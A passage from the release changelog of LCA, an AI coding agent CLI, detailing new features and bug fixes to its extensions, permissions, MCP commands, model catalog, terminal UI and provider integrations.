  own, and a hint never approves anything (ADR-0047). A first-class tool path
  passes no hints and is unchanged. The one remaining prompt that still drops
  hints is the SDK's embedder callback, which is filed as a follow-up.
- **The conformance suite compiles its fixture once per row, not three times**
  (gh #449). Two `lca-ext-host` rows sat at ~1.6x the test harness's ceiling and
  timed out on a loaded runner: they were compiling the same WASM component two
  and three times inside a single row, for things the first compile already
  answered — the guest's schema, and a second scripted dialog verdict. Each
  compile costs about six seconds in a test build, and it cannot be shared
  across rows because the harness runs every test in its own process. Removing
  the redundant loads took the two rows from 73–77 s to 26–27 s and the whole
  file from 110 s to 66 s, so no timeout override was needed. A regression test
  now pins the compile count per row, because the durable invariant is how many
  times a row compiles the fixture, not how many seconds it takes.
- **`webfetch` works in the sandbox** (gh #302). The `tool` world imported
  every capability a tool might need except the network, so a tool-world guest
  could not fetch at all: `webfetch`'s tool existed only on the native path and
  returned a deferral message in WASM mode. The world now carries
  `import lca:host/net@0.6.0`, and both halves of `webfetch` run the *same*
  `fetch` → `convert` pipeline over a `NetView` their mode supplies, so the two
  produce identical bytes for the same input. Redirects are now followed (up to
  five hops, in the shared pipeline, because a redirect changes the host being
  asked and that is a consent question the capability deliberately leaves to its
  caller) instead of failing on the 302. The import is a breaking *contract*
  change but additive for old artifacts — the host satisfies an import whether
  the guest calls it or not — which is proven, not asserted: a tool component
  built before the import still loads and runs. Consent is unchanged:
  `[capabilities.net]` is still required, an ungranted host still asks on a
  tool-world call (the model or user chose the URL), every other world keeps the
  plain deny so a provider probe never pops a modal, and deny rules still win.
- **Costs and context limits now cover real models, from a real catalog**
  (gh #260). The hand-curated eight-model price table inside `lca-core` is
  gone; prices, context windows, and reasoning flags come from a
  build-time stripped [`models.dev`](https://models.dev) catalog embedded in
  the binary (about 134 KiB gzipped, from 231 providers and 9,075 models),
  plus an optional drop-in at `~/.lca/catalogs/models.json` that takes
  precedence over it. Lookups are keyed by provider *and* model, so the same
  model resold at two prices bills correctly on each. A model the catalog
  does not list still records tokens only - no invented rates. `lca-core`
  now names no vendor at all. Refreshing the catalog needs a rebuild: there
  is still no runtime network call (FR-CFG-3). The catalog also carries each
  model's context window; `lca_registry::models` and
  `lca_core::catalog_context_window` expose it, and the provider
  extension's own window resolution is the remaining place to wire it.

  **A CI-built binary carries the checked-in stub catalog, not models.dev**
  (13 models across 5 providers: `openai`, `anthropic`, `google`, `deepseek`,
  `groq`). A release build never fetches: NFR-17's reproducible double build
  runs two independent `CARGO_TARGET_DIR` builds and compares hashes, so a
  network fetch in either half could fail the gate on unrelated upstream
  variance. Build with `LCA_MODELS_CATALOG=<api.json>` to embed the full
  matrix; the two builds then read the same pinned file and stay
  byte-identical. Developer builds still fetch and cache as before, at
  `$CARGO_TARGET_DIR/models-catalog.json.gz`.
- **`lca mcp add|remove|list|login|logout` manages servers from a shell**
  (gh #418 Phase F, gh #73; pi's `pi mcp`). The verbs work outside a session,
  so a script or an agent can run them through `bash`, and they are not gated
  by `--no-mcp` or the enablement record — managing a disabled setup is the
  point. `add` writes the user file or, with `--local`, the project's, and
  refuses an option that belongs to the other transport instead of ignoring
  it. `list` connects each server for the length of the command, reports
  state, tools, exposure, resources, and the stderr tail of a failure, and
  exits 1 on a config error or a non-connected enabled server; `--json` is
  machine-readable. `remove` takes the scope it was asked for and, when the
  entry lives in the other one, names that scope and the flag that reaches it.
  `login` captures the 401 challenge, runs the OAuth flow (browser plus the
  loopback callback, with the pasted-redirect fallback for a headless run),
  and reports the tool count. `logout` deletes the stored credentials.
  `--oauth-client-secret` is never echoed and never written to `mcp.json`: it
  goes to the `mcp` credential namespace.
- **`--no-mcp` skips MCP for one run** (gh #418 Phase E, pi's flag of the
  same name). No server process starts and no remote endpoint is contacted.
  It is a per-run flag like `--no-tools`: it never writes the enablement
  record, which stays `/mcp disable`'s job.

### Fixed
- **`/permissions deny read <file>` now actually refuses the read** (gh #261).
  The command accepted it, confirmed `deny rule read muffin-recipe.txt`, and then
  did nothing — because rule matching compares the glob against the action's
  *absolute path*, so the `read ` verb became part of the pattern and matched
  nothing; and even without the verb a bare relative filename is an exact
  comparison against `/home/you/proj/muffin-recipe.txt`, so it missed too. The only
  thing that worked was `*muffin-recipe.txt`. A rule is now **compiled** when it is
  entered: `read <path>` and `write <path>` name the action kind and the path is
  turned into a pattern the matcher can compare (a relative path spans directories;
  an absolute path or an existing glob passes through untouched). The confirmation
  line states the pattern that will actually be matched, and what you typed when
  the two differ:
  `deny rule `*muffin-recipe.txt` for read actions (from `read muffin-recipe.txt`)`.
  Existing `*muffin-recipe.txt` rules keep working. Deny still beats allow at any
  scope, and a deny still never prompts. Two shapes are refused at entry instead of
  being stored as dead rules: a word one keystroke from a verb (`raed secrets.txt`
  — did you mean `read`?) and a path of only wildcards (`read *`). A deny rule that
  silently does nothing is worse than no rule at all, because the user stops
  watching.
- **The Antigravity extension no longer advertises image generation it does not
  do** (gh #279). Its manifest description — the text you read before installing —
  and its catalog row both said *"Google Antigravity models, including image
  generation, via subscription login"*, while `is_selectable` refused every model
  whose id contains `image`. It now reads "Google Antigravity's Gemini and Claude
  models, via subscription login", which is what the code offers. The description
  was the side that moved, deliberately: the provider stream has no event an image
  *result* could arrive in (`StreamEvent` carries text, reasoning, tool calls,
  usage, errors and vendor events — and the extension's only vendor event is the
  thinking signature), so enabling image models would be a feature with no path,
  not a fix. `ContentBlock::Image` is the request side — an attached image becomes
  Gemini's `inlineData` part — which is image input, not generation. The provider
  reference (`pi-antigravity`) *does* generate images, through a separate direct
  image endpoint and a `generate_image` tool, neither of which LCA has; that is why
  the claim looked plausible and why the honest fix is to stop making it. The
  provider doc's `vendor-event` section, which claimed the channel exists to carry
  image results, now says what is actually emitted, and a drift guard keeps the
  manifest, the catalog row, the doc and the filter from disagreeing again.
- **An MCP server's own error reaches you, on both transports** (gh #336). Per
  JSON-RPC 2.0 a server that cannot parse the request id — or hits any
  transport-level failure — answers with `"id": null`. The SSE selector was taught
  that in an earlier cycle, but the **stdio** selector still classified such an
  error as "an id that is not ours" and reported `answered without an id … the
  stream is desynchronized`: LCA's guess, and a false one, with the server's
  `"error"` payload dropped. That is where the issue was originally filed from.
  Both selectors now classify a null-id error as a protocol-level answer and
  surface the server's `message` and `code` verbatim, inside LCA's own context
  rather than rewritten. Notifications (no `id` key) are still skipped, a foreign
  id is still a desync, an error for *our* id is still an attributed answer, and a
  reply we can attribute still wins over an unattributable error in the same
  envelope. Side by side on the same mock server:

  ```
  before: MCP server answered without an id (wanted id 2); the stream is desynchronized
  after:  MCP server errored: {"code":-32700,"message":"Parse error: could not read request id"}
  ```
- **A synchronous extension call no longer spawns a thread** (gh #286).
  `WasmExtension::blocking` ran `std::thread::spawn(..).join()` on every call, so
  each `render`/`on_event` — one per TUI frame — and each stream delta created and
  reaped an OS thread: syscalls, stack allocation, and latency jitter on the
  hottest path in the interface. Each extension now owns one long-lived driver
  thread, created on first use and reused for every call. Measured on this box,
  medians of 500-call runs (three runs each way): **~689 µs/call before, ~273
  µs/call after** — about 415 µs off every frame that touches an extension's UI.
  The thread still exists because the guest's WASI is linked synchronously, so a
  guest doing file I/O must not run on a runtime worker; it is now created once per
  extension instead of once per call. Cancellation is unchanged and pinned: an
  epoch bump still traps a guest mid-call wherever it runs, a trap still evicts the
  instance cache and disables the extension, and dropping an extension shuts its
  driver down. The driver holds its extension *weakly* — a strong handle closes a
  reference cycle that would keep the extension and its instance cache alive for
  the process lifetime, which the shutdown row caught in the first version of this
  change.
- **A typo in a manifest's `worlds` list is refused, not installed as an
  extension that does nothing** (gh #288). `worlds = ["contxt-transform"]` — one
  transposed letter — used to install successfully and load as an extension whose
  world set matched nothing: the install reported success, no error appeared
  anywhere, and the extension silently did nothing. Every entry is now validated
  against the world vocabulary at parse, and the refusal names what you wrote,
  lists the vocabulary, and suggests the nearest match (`did you mean
  'context-transform'?`). Two adjacent holes closed with it: a non-string entry
  (`worlds = ["tool", 7]`) used to be dropped on the floor by a `filter_map`,
  leaving a silently shorter list, and a duplicate (`["tool", "tool"]`) was
  accepted even though the schema already said `uniqueItems`; both are errors now.
  The `hooks-*` names are validated as a **fixed set**, so `hooks-tpyo` is refused
  exactly like any other typo rather than passing a prefix check. The vocabulary
  now lives in one table (`lca_ext_abi::WORLDS`) that both the manifest validator
  and the loader's dispatcher read — it had been three copies (a `match` in the
  dispatcher, a `==` chain in the loader, and the schema's `enum`), which is how
  the bug arose — and tests keep the schema, the authoring guide, and every
  shipped `extensions/*/extension.toml` in step with it. The loader's own world
  checks (`.any(|world| world == "ui")`, nine of them) now ask in terms of the
  `World` enum too, because a typo there was invisible to every validation test:
  the name the author wrote was accepted, and the loader silently never matched
  it.
- **A theme's missing roles fall back through a declared parent instead of
  guessing** (gh #387 gap 5). A theme file under `~/.lca/themes/` may name only
  some roles, and everything it omits used to resolve to `Text` (or to whatever
  the base palette happened to hold) — so a theme written a year ago could start
  rendering differently the moment a role was added, and a *background* role
  could be handed a foreground colour. Every role now declares a colour slot and
  a parent in the same slot, resolved once at load: `mdLink`, `mdCode`,
  `mdListBullet`, `syntaxKeyword`, `customMessageLabel` and `bashMode` follow
  `accent`; `syntaxType` follows `mdCode` and then `accent`; the thinking levels
  form a linear ramp where naming one level sets every hotter level. Setting a
  parent carries its children, naming a child still wins, and a role with no
  named ancestor keeps the base palette's own value — so a two-line theme does
  not flatten the whole palette onto one colour. The table is validated at load:
  every role has exactly one entry, no parent crosses the foreground/background
  boundary, and a declared cycle fails with the loop named. An unknown role name
  is still skipped, so a theme written against a newer LCA keeps loading.
  `docs/configuration.md` now documents the rule, role by role, with a test that
  fails if the doc and the table ever disagree.
- **`/reload` re-reads the active theme file.** It refreshed the `/theme`
  picker's list of names and then reported "reloaded: … themes …", but the
  palette on screen was never re-applied — so editing a theme and reloading
  changed nothing until a restart. Found while verifying the fallback chains
  above: set one parent role, edit it, `/reload`, and the frame was unchanged
  while the notice claimed otherwise.
- **The thinking-level border is a ramp you can read** (gh #387 gap 4). The
  seven levels are the one ambient signal of how much reasoning budget a turn is
  spending, and they were hand-picked hex with no ordering relationship at all:
  measured in OKLCH, the dark palette's last four steps moved 0.01–0.02 in
  lightness and two of them had *identical* hue (318.33° → 318.24°), so `high`
  and `xhigh` were the same colour to the eye. The light palette was worse — its
  lightness went up and down across the seven (−0.19, +0.01, −0.01, −0.03,
  −0.09, +0.04) and its hue reversed twice. Both now run one ladder: hue rotating
  slate → periwinkle → violet → magenta → flame, chroma rising at every step, and
  lightness moving *away* from the page by even amounts (a 1.2–1.3× spread
  between the largest and smallest step, where the dark palette used to be
  11.7×). On a light terminal the ramp steps *down*, because a ramp that got
  lighter there would fade into the background. With `ui.theme = "system"` the
  ladder is anchored to your terminal's reported background instead of a nominal
  one, so a Solarized session gets a Solarized ramp. `max` ends at flame rather
  than pi's red, which is the error colour's own hue — at `max` thinking the
  border and an error would otherwise look identical. In the plain theme, where
  every role is identity, the footer still names the level in text (NFR-28).
- **`system` message and tool panels are visible, and `COLORFGBG` 7/8 is no
  longer inverted** (gh #387 gaps 1 and 2). With `ui.theme = "system"` the
  user-message band and the custom band were set *equal to* the terminal's
  reported background, and the tool panels and selection wash inherited the
  same flatness from the scheme base — so a user message, a tool card, and the
  transcript all looked alike. Each panel is now derived from the probed
  background: the family's hue, the background's lightness stepped one
  perceptual notch away (lighter on dark, darker on light), and a floor of the
  background's own chroma so Solarized surfaces stay Solarized and Tokyo Night
  stays Tokyo Night. The step is identical for every family, so text contrast is
  equal across cards and the state reads by hue alone; the pending card is
  deliberately neutral, so it cannot collide with your own band. A terminal that
  reports no background keeps every panel transparent, so a translucent terminal
  is not painted over. Separately, `COLORFGBG` classified ANSI 7 (white) as dark
  and ANSI 8 (bright black — Solarized Dark's own background) as light, exactly
  backwards; indices now classify the way Vim and pi do, both `fg;bg` and
  `fg;xpm;bg` shapes are read, and an unusable value falls back rather than
  guessing. Also fixed: the default `ui.theme = "auto"` never rebuilt the theme
  from a reported background (the check tested the literal string `system`),
  so the panel derivation would not have run on an unconfigured install.
- **Typing works while startup finishes, and `Ctrl+C` is honoured from the
  first frame** (gh #400, type-while-loading slice). The terminal entered raw
  mode and started reading only *after* the extension registry, config, and
  session had loaded, so the startup window was deaf: text typed in it was held
  by the tty and appeared late in one lump after the header, and `Ctrl+C` did
  nothing at all — a user trying to leave a slow start had to wait for it, then
  press again (gh #225's armed exit meant the first press was simply spent). The
  terminal is now claimed before the load, buffering into an ordered list the
  interactive loop adopts and drains — same reader, same receiver, no handover
  gap — so keystrokes typed during startup land in the editor in the order they
  were typed, a bracketed paste stays one atomic segment, and a quit key acts.
  `Ctrl+C` is recognised in all three spellings the terminal uses (the raw byte,
  Kitty CSI-u, and xterm modifyOtherKeys); the two protocol forms are what a
  real terminal actually sends once the keyboard protocol is negotiated.
- **A project override can be seen and cleared** (gh #397, tri-state slice). A
  project override has three states, not two — the project file says nothing
  (inherit the user file or the default), says on, or says off — and the
  interface could only express the two set ones. `/settings` now shows each
  boolean key's project state as a word (`project inherit` / `on` / `off`) and
  cycles it with `Tab`. Returning to `inherit` **removes** the key instead of
  writing `false`, because a `false` written to stop overriding would keep
  beating the user file it was supposed to yield to; clearing the last key
  removes the emptied file so the round trip is byte-identical. `Enter` still
  writes the user file, `Tab` writes this project's: two different files, two
  different consequences, and the row names the source that actually won. An
  override in an untrusted project stays inert and says so (FR-PERM-9). Also
  fixed while there: writing `ui.quiet_startup` through `/settings` used to
  persist the TOML **string** `"true"`, which the loader then refused on
  `/reload` ("expected true, false, or \"header\", got a string") — a write the
  user could not read back.
- **The footer tells the truth about git, and stops reading the disk on every
  frame** (gh #389, closing #330). The branch was read from `<cwd>/.git/HEAD`
  and nothing else, so it vanished when you ran the agent from a subdirectory,
  from a linked worktree (where `.git` is a *file*), or on a detached HEAD —
  and a `reftable` repository (Git ≥2.45) printed the placeholder `.invalid` as
  if it were a branch name. Discovery now walks up to the repository root,
  follows the `gitdir:` indirection, shows a detached HEAD as its short object
  id, and resolves a `reftable` HEAD through `git --no-optional-locks` (so it
  never takes `.git/index.lock` out from under your own commit). The walk is
  bounded, and it is cached on a 2-second cadence driven by the existing tick
  rather than done per repaint: the footer repaints on every streaming delta, so
  a read there scaled with filesystem latency on the UI thread — a thousand
  frames now perform zero reads. An expired cache keeps the last known branch
  rather than blanking, because a footer flickering between `main` and nothing
  is worse than one that is a second stale. Also: a fresh session no longer
  prints `↑0 ↓0 R0 W0 0.0%` (each counter appears only when it carries
  information), `~` shortening respects a path boundary so `$HOME2/x` is not
  rendered as yours (`USERPROFILE` is now consulted on native Windows shells),
  and a long row degrades by dropping the provider prefix, then the context
  cell, before it truncates.
- **`$EDITOR` no longer adds a blank line to the prompt** (gh #388 gap 4).
  Every POSIX editor — `vim`, `nvim`, `nano` — terminates the file it saves
  with a newline, and the buffer was read back verbatim, so editing a one-line
  prompt came back as two lines with an empty second one. Fix the typo, get a
  message with a blank line you never typed. Exactly **one** terminator is now
  stripped, never `trim_end()`: a prompt you deliberately ended with a blank
  line keeps it. CRLF and a lone CR count as terminators (so a Windows editor
  leaves no stray carriage return in the composer), a leading UTF-8 BOM is
  stripped, an empty buffer clears the prompt rather than reusing the old text,
  and undecodable bytes refuse the edit instead of silently mangling it.
- **The dock keeps its height, and compaction has a status row of its own**
  (gh #388 gap 2). The footer's status line was pushed only once there was
  something to say, so the first turn added a row and every later frame kept
  it: the dock grew by a row the moment a turn started, moving the whole
  transcript above it. The row is now reserved whether or not it has text, so
  a turn's start and end leave the dock's row count unchanged. Separately,
  compaction used to be handled *outside* the separator - a compacting
  interface showed `Working` with no way to tell why, or nothing at all. It is
  now a first-class `SeparatorState::Compacting` carrying its reason
  (`manual`, `threshold`, `overflow`), rendered in the same row a turn uses and
  agreeing with the tab badge and taskbar spinner about what counts as work.
- **A collapsed tool card shows the tail, ticks while it runs, and tells
  `!` from `!!`** (gh #391). Three gaps in the preview pass, and the first
  was the serious one: the preview sliced five *logical* lines and then
  wrapped them, so one 4,000-character minified line became ~50 visual rows
  inside a card that called itself collapsed - and the five kept lines were
  the `Compiling …` boilerplate while the pass/fail summary sat at the tail.
  It now wraps first, keeps the last five *visual* rows for shells with the
  `… (N earlier lines, ctrl+o to expand)` marker above them, and keeps the
  head for tools that read top-down (`ls`, `grep`), all cached per width. A
  running card shows `Elapsed 4.2s` ticking on pi's three duration tiers and
  freezes to the recorded `Took` when it settles - a replayed session shows
  its historical time and never animates - driven by the interface's existing
  tick rather than a second clock. `!!` now draws quiet where `!` keeps the
  accent color, and both wear the marker the user typed, so the context
  boundary survives a terminal with no color (NFR-28). The tool layer's
  in-band `[full output: …]` footer is stripped before the preview, so it no
  longer spends two of the five tail rows.
- **Replacing the transcript drops the old selection** (gh #403 gap 1). A
  selection lives in *content* coordinates, so after a `/resume` switch, a
  `/tree` branch jump, a fork, a clone, or an import the old rectangles
  pointed at rows holding different text - highlights over content nobody
  selected, and a copy that returned bytes from a transcript that was gone.
  The reset now happens at the one seam every replacement path shares (a
  transcript *generation* that only a clear moves) rather than at five call
  sites, so a sixth path cannot forget it, and it drops the multi-click run
  as well as the rectangles (pi's `resetTextSelection` shape) so the next
  click cannot continue an old word-or-line run. A resize, a streaming
  delta, and a marker repaint leave the generation alone and keep the
  selection, which is pinned in the other direction.
- **`/bug`, `/export`, and `/import` run** (gh #443). Each had a working
  implementation and a `/help` line, but the interface router admits a name
  only when it is in `slash_commands`, and none of the three were — so all
  three answered `unknown command` and their code was unreachable. The host's
  own command list is now one constant (`HANDLED_NAMES`) that `slash_commands`
  derives from, and two guards keep the triangle honest: every registered name
  has a dispatch arm (a listed-but-unhandled name used to fall through to the
  extension dispatcher and silently do nothing), and every routed command has
  a `/help` line (which is how `/label`, `/labels`, `/jump`, `/rename`, and
  `/extensions` were reachable but invisible).
- **`tool.edit_requires_read` now governs extension editors too** (gh #436).
  The setting promised "refuse an edit to a file this session has not read",
  but `hash_edit` wrote through the capability engine's `fs_write`, which never
  consulted the read tracker the built-in `edit` uses — so the staleness guard
  had a hole exactly one extension wide. The issue left the fix as an owner
  call: make the tracker govern, or document an anchor-guarded exception. The
  exception is false, and three measured paths say so: a 3-character line hash
  carries no file identity (an anchor fetched from one file edits another), a
  change-then-revert revives a stale anchor, and only duplicate lines are
  caught. An anchor proves "this text was in *some* read"; the flag promises
  "this file was read recently". So `lca-tools` now keeps one process-scoped
  read record that the built-in `read` writes and both editors consult, with a
  single shared refusal string — two editors answering differently for one rule
  would have been the same defect in a new place. Creating a new file is never
  gated (nothing to be stale against), and with the flag off, blind edits still
  land, as pi does.
- **The user guide now names every command users can run, and stops
  promising a reload it does not do** (gh #419). `docs/usage.md` read like
  an exhaustive command list while omitting nine that ship; it is now a
  complete table, with `/help`'s own one-line text. Three of those commands
  - `/bug`, `/export`, `/import` - turned out to answer `unknown command`
  (fixed above in gh #443). Separately, three docs promised `/reload`
  applies keybinding edits without a restart, which
  is true everywhere except the prompt editor, which keeps its startup key
  map - measured in a pane, tracked as gh #332, and now stated as what
  works, what does not, and what to do about it.
- **A headless client can see that its message was accepted, not just
  drained** (gh #426). `docs/headless.md` documented `queue-queued` with a
  `mode` field and nothing emitted it, so a `--mode json`/`--mode rpc` script
  saw the `queue-flushed` drain without ever seeing the accept - and "queued
  and later injected" was indistinguishable from "never queued at all", which
  is the one thing the steering queue exists to distinguish. The accept now
  goes out from the same sink as the drain, the moment the queue takes the
  message, so it always precedes the flush; `mode` is the ADR-0038 submit mode
  actually used (`steer` / `follow-up`), never a default. A cancelled queue
  announces its accept and no drain, as it should. The #264 drift guard's
  `PRODUCED_ELSEWHERE` exception is gone and the guard is green - the proof
  the doc and the code agree again. Guard:
  `tests/regressions/426-queue-queued-is-emitted.rs`.
- **The slowest end-to-end install row now has a budget it can actually meet**
  (gh #429). `e2e_install`'s Phase 5 exit test — the one that installs from OCI
  *and* an HTTPS archive, grants, runs a turn, updates and removes — took 66–71 s
  under 2× load against a 120 s cap: passing, but with only ~1.7× margin, so a
  slower runner would eventually fail it for a reason unrelated to the product.
  The doubled-fixture theory turned out to be wrong, and measurement said so:
  fixture setup is 0.12 s of a 42 s idle run, while 94% is two turns at ~12 s
  each, because every turn-shaped spawn loads an installed WASM component and
  `wasmtime::component::Component::new` costs 21.8 s in a test build against
  1.7 s in release. Sharing setup could not have helped and splitting would have
  spread a fixed per-process cost across rows without lowering the total, so the
  row gets a nextest override scoped to its exact name, budgeted at twice the
  worst of seven loaded measurements (50–104 s) with the stage breakdown and the
  arithmetic in the config, and verified in both directions: a sibling row is
  still terminated at the default 120 s while this one survives past it.
- **The taskbar spinner survives a long turn, and tab status covers
  compaction, shell runs, and install consent** (gh #369). `OSC 9;4`
  progress was written once at turn start, but terminal emulators put a
  ~10-15 s watchdog on the sequence so a crashed CLI cannot spin a taskbar
  forever - so any turn longer than that (most of them) silently lost its
  indicator mid-flight. It is now re-emitted once a second from the
  interface's own 50 ms tick, not a new thread, and stops dead when the turn
  does. `OSC 7501` tab status covered turns only: a background `/compact`
  and an inline `!`/`!!` run now badge `working` (one `WorkKind` feeds both
  the badge and the spinner, so they cannot disagree), and the `/extensions`
  install-consent prompt - the one modal missing from the blocked list -
  badges `blocked`. States still emit on transition only, and a
  suspend/resume (`$EDITOR`) now restores the badge instead of leaving the
  tab blank. Guard:
  `tests/regressions/369-osc-keepalive-and-status-coverage.rs`.
- **The conformance fixture can no longer go stale against the ABI** (gh #427).
  The committed `extensions/conformance/fixtures/component.wasm` failed to
  link with `no exported instance named 'lca:ext/hook-message-end@0.6.0'` —
  a link error that looks like a host bug to anyone installing it. The
  package's fixtures had no refresh step anywhere (the publish workflow
  refreshes five other extensions' fixtures, never this one), so when the hook
  worlds landed in `wit/` the source moved on and the binaries did not. The
  stale file was an **unconsumed twin**: byte-identical to `tool-world.wasm`
  when it was added by the 0.5.0 release commit, referenced by nothing in
  history — so it was removed rather than rebuilt, which would have doubled the
  very rebuild-both-or-drift trap that caused this. The fixture tests actually
  load stays, byte-identical to a fresh build, and three guards keep it that
  way: `scripts/wasm-check.sh` byte-compares it against its own build on every
  push, a load guard in `lca-ext-host` links every fixture against every world
  the manifest declares, and a regression row refuses to let any committed
  fixture sit without a test file that names it.
- **`lca ext install` pulls from a real registry again** (gh #308). Three
  defects sat in one fetch path. The post-401 retry checked `is_success()` and
  nothing else, so the *normal* ghcr blob shape - 401, then a token, then a 307
  to the CDN - died with `HTTP 307 Temporary Redirect after authorization`;
  the redirect loop existed, on the one attempt that did not need it. The token
  parse read only `token` and ignored the spec's `access_token`, so a registry
  answering the other field left the retry anonymous. And the client was a bare
  connector: no `HTTP_PROXY`/`HTTPS_PROXY` (the `net` client has had them since
  gh #145), no byte cap, no timeout - so a hostile or stalled registry was
  accumulated in full *before* the digest ran, which inverts
  digest-before-install. All three now share one redirect loop with one
  five-hop budget and the same cross-origin rule (a redirect to the CDN drops
  the bearer; it never needed it and forwarding it is a leak), accept either
  token field and refuse by name - quoting the endpoint - when neither is
  present, and bound every fetch in time and bytes *while reading*. The proxy
  rules are the `net` client's, spelled out in `docs/environment-variables.md`
  so the two cannot drift.
- **An enterprise Copilot account gets its hosts validated and a refusal
  that says what to do** (gh #282). `login_options` asks for an
  `enterprise-domain`, and the flow then requests
  `https://<enterprise>/login/device/code` — but the ad-hoc `net` grant
  offer only ever saw the manifest's declared host (`github.com`), because
  the enterprise domain is field data. The offer runs *after* a successful
  `login-submit`, so the submit's own first request was denied with
  `matches no granted pattern` and no way forward. The field is now
  validated as a hostname (a scheme, path, port, user info, wildcard or
  whitespace is refused at the field with the command that fixes it), the
  three hosts an enterprise account needs are derived in one place and
  shared with the inference URL so the granted host is the requested host,
  and an ungranted enterprise login now names every derived host plus
  `--allow-host` for each and points at the interactive path. `github.com`
  derives no extra hosts and its failures are never rewritten. Guard:
  `tests/regressions/282-enterprise-hosts-offered.rs`.
- **Copilot's discovered models keep their real context windows** (gh #283).
  Live discovery mapped every model from GitHub's `/models` to
  `context_window: 0`, discarding the curated table's windows. Zero is not
  "small" here - the footer reads it as `ctx ?` and the FR-SESS-4 threshold
  falls back to `docs/compaction.md`'s 128k estimate, which is right only for
  a model whose real window happens to be 128k. Copilot's curated figures are
  200k, so every Claude and o-series session was using a threshold far below
  the real one: it compacted early, and the footer told the user nothing. Rows now resolve through the
  precedence the `openai-compatible` provider already uses, narrowed to what
  this gateway publishes: the curated table wins for an id it knows (its
  figures are vendor-documented; the account's tier can be narrower), the
  endpoint's `capabilities.limits.max_context_window_tokens` sizes an
  uncatalogued id (falling back to `max_prompt_tokens`, as opencode's decoder
  does), and nothing is invented when neither answers - the footer keeps
  `ctx ?`. The same mapping stops echoing the id as the name and forwards the
  endpoint's `max_output_tokens` and capability hints (`image.vision`,
  `thinking_levels`) through the extras channel; that last part needed the
  WASM guest to stop dropping extras, since the provider ships as a
  component. Guard: `tests/regressions/283-discovered-models-keep-their-windows.rs`.
- **`/login` now lists every provider that can sign in** (gh #297). Six
  subscription providers - `antigravity`, `codex`, `grok`, `kimi-coding`,
  `meta` and `openrouter` - sign in through their own OAuth or device-code
  flow and declared no picker presets, and the picker only listed providers
  with presets. A user with a ChatGPT Plus, SuperGrok, Meta, Kimi or Google
  subscription saw a picker that did not mention any of them, and could only
  sign in by already knowing the undocumented `/login <name>` spelling. Those
  providers now declare `[login] identity = true` in their manifest, and a
  bare `/login` shows `Sign in with <provider>` for each; choosing the row
  runs that provider's own flow.

  Declared rather than discovered, deliberately: the only way to *ask* a
  provider whether it can sign in is to call its `identity_login`, which
  starts the flow - opening a browser or blocking on a device poll for every
  installed subscription provider the moment `/login` opens. The declarative
  marker also means the pick path had to learn a second route: these
  providers do not implement `login-submit`, whose trait default answers
  "ok" having stored nothing, so a synthesized row routed down the submit
  path would have reported a successful sign-in and left no credential.
  Guard: `tests/regressions/297-login-lists-every-provider.rs` and
  `tests/regressions/297-providers-declare-their-sign-in.rs`.
- **The antigravity request no longer sends your system prompt twice** (gh
  #280). `build_request` pulled every system message into `systemInstruction`
  (correct) and then walked the same messages into `contents` again, because
  the role match ended in a `_ => "user"` wildcard that swallowed
  `MessageRole::System`. So every request carried the whole preamble twice:
  once as instructions, once as a prior user turn. That billed the largest
  fixed block in the request on every turn, framed directives as if you had
  said them - a fidelity problem and a prompt-injection surface - and put the
  preamble in the leading `contents` slot, so the cacheable prefix shifted
  whenever anything upstream touched the instructions. A system message is now
  never a turn, and the arms name every role so the next variant cannot fall
  into `"user"` the same way. Extra system messages (a transform could add one)
  merge into `systemInstruction.parts`, the array shape pi-antigravity uses,
  rather than being dropped; uncollected blocks are appended, already-collected
  ones are not repeated, and `parts` is never empty. Tool turns, the
  `thoughtSignature` sibling placement, and the model-fallback path are
  untouched.
- **A second compaction no longer forgets the first one's summary when the
  model is unavailable** (gh #281). The mechanical fallback - what runs when
  the summarization call fails or has no budget - selected the host's carried
  `previous-summary` marker records correctly but then decoded every one of
  them with a hardcoded `compaction` kind. That branch reads a `summary` key;
  a marker record keeps its text under `data.text`, so each carried summary
  decoded to the empty string and vanished. The practical effect: on a long
  session that had to compact more than once without a working model, the
  `Earlier summary:` line was blank or absent and every distilled fact from
  the first pass was gone. Each excerpt is now decoded by its own kind, an
  empty summary leaves no stray header, and the 600-character cap and
  ordering are unchanged. Guard:
  `tests/regressions/281-mechanical-compaction-carries-summaries.rs`, plus six
  rows in `extensions/compaction-default/tests/compaction.rs`.
- **`hash_edit` can finally be called** (gh #285). The tool resolves line
  ranges by 3-character content hashes, and the only function that produced
  those hashes had **no caller outside the crate's own tests**: the built-in
  `read` answers with decimal line numbers, and the extension exported neither
  a `tool_result` hook nor a `hash_read` tool. So the model could never see an
  anchor, and a tool whose arguments cannot be constructed is a tool that does
  nothing — it shipped, was listed, and was unusable. It now also exports the
  `hooks-tool-result` world and annotates a successful text `read` with a hashed
  gutter in front of each line, so the anchors arrive with the read the model
  was already going to perform: one read, one tool, no second read path, no new
  capability. Only `read` results are touched, only when the line-number format
  parses, and anything unparseable passes through byte-identical — an
  annotation hook must never make a result worse. Its writes still bypass
  `ToolExecutor`'s read tracker, because the tracker is private to `crates/lca-tools`
  and unreachable from an extension (a follow-up needs that API change); what
  holds instead is the property the tracker exists for — an anchor only exists
  because a read produced it, and a changed file stops matching it, so no stale
  write lands.
- **The queued-message band behaves like pi's, and a compaction no longer
  refuses your typing** (gh #401). Three queue-UX gaps around the shipped
  abort rescue: (1) stopping a turn now says
  `Restored N queued messages to editor` and merges the queue *ahead of*
  whatever you typed while waiting, `\n\n`-separated with the caret at the
  end - before, the restore was silent and a live draft overwrote it; (2) a
  prompt typed during `/compact` or an auto-compaction is queued for after
  it (`Queued message for after compaction`) instead of being turned away,
  then flushes in order - leading commands, then the first prompt starting
  the turn, the rest behind it - and rolls back whole if no turn can start;
  (3) the band labels messages `Steering:` / `Follow-up:` (pi's words) and
  hints `↳ alt+up to edit all queued messages` from the live binding
  registry, with `Alt+Up` (pi's key) doing the restore on demand. `Alt+Up`
  therefore leaves the prompt-jump binding, which keeps `Shift+Up` and
  `Ctrl+Up`; `Alt+E` survives as the second dequeue spelling. The abort
  rescue itself is unchanged and now pinned by a regression row.
- **A rate-limited provider's `retry-after` is honoured again** (gh #278).
  Every provider reads the HTTP `retry-after` header and appends it to the
  error text, where the host's retry engine parses it (gh #52) — but the
  anthropic extension closed the response handle *before* reading the headers.
  `net_close_response` drops the response from the host's handle table, so the
  read answered `NotFound`, the `&&` chain short-circuited, and the server's
  backoff intent was silently discarded: the client retried on its own
  exponential schedule instead of the delay the server asked for. Two sibling
  extensions had the same class of defect reached differently —
  `openrouter` and `openai-compatible` (the default provider) never read the
  header at all, so a 429's delay was lost either way. All three now read it
